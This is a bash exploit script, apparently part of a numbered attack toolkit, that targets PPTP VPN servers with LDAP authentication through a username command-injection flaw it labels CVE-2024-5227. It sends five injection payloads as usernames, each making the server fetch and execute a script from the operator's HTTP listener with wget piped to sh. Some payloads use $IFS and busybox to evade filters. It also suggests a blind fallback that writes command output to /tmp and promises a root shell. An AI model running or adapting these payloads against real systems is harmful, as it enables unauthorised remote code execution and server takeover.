#!/usr/bin/env bash
# 05b_pptp_cve_2024_5227.sh — CVE-2024-5227 PPTP username injection attempts.
# Preconditions: PPTP server on target with LDAP auth; TCP 1723 + GRE reachable
# (GRE/proto 47 often blocked from home; ideal from the venue's Wi-Fi side).
# Success is an HTTP hit on your listener, NOT a VPN session.
#
# Usage: sudo ./05b_pptp_cve_2024_5227.sh <target> <your_ip> [port]
#        (run a listener first: python3 -m http.server 8000, or 05 --listen)
set -euo pipefail

TGT=${1:?usage: $0 <target> <your_ip> [port]}
ME=${2:?your callback ip required}
PORT=${3:-8000}
URL="http://$ME:$PORT/p.sh"

command -v pptp >/dev/null || { echo "[!] install pptp-linux"; exit 1; }
command -v pppd >/dev/null || { echo "[!] install ppp"; exit 1; }

echo "[*] checking 1723 on $TGT"
if command -v nmap >/dev/null; then
  nmap -Pn -p 1723 --reason "$TGT" | sed -n '1,12p'
fi

PAYLOADS=(
  "x;wget -qO- $URL|sh;"
  "x\`wget -qO- $URL|sh\`"
  "x;wget\$IFS-qO-\$IFS$URL|sh;"
  "x;busybox\$IFS\wget\$IFS-qO-\$IFS$URL|sh;"
  "x|wget -qO- $URL|sh"
)

i=0
for u in "${PAYLOADS[@]}"; do
  i=$((i+1))
  echo -e "\n[*] attempt $i/5 username: $u"
  timeout 15 pptp "$TGT" --phone "" --username "$u" --password 'x' --debug 2>&1 \
    | grep -Ei 'pppd|chap|pap|connect|error|exit|LCP' | tail -12 || true
  sleep 3
done

echo -e "\n[*] done. If a callback hit /p.sh, root shell or beacon ran."
echo "[*] blind fallback: username 'x;id>/tmp/pptp.out;' then read via a second vector."
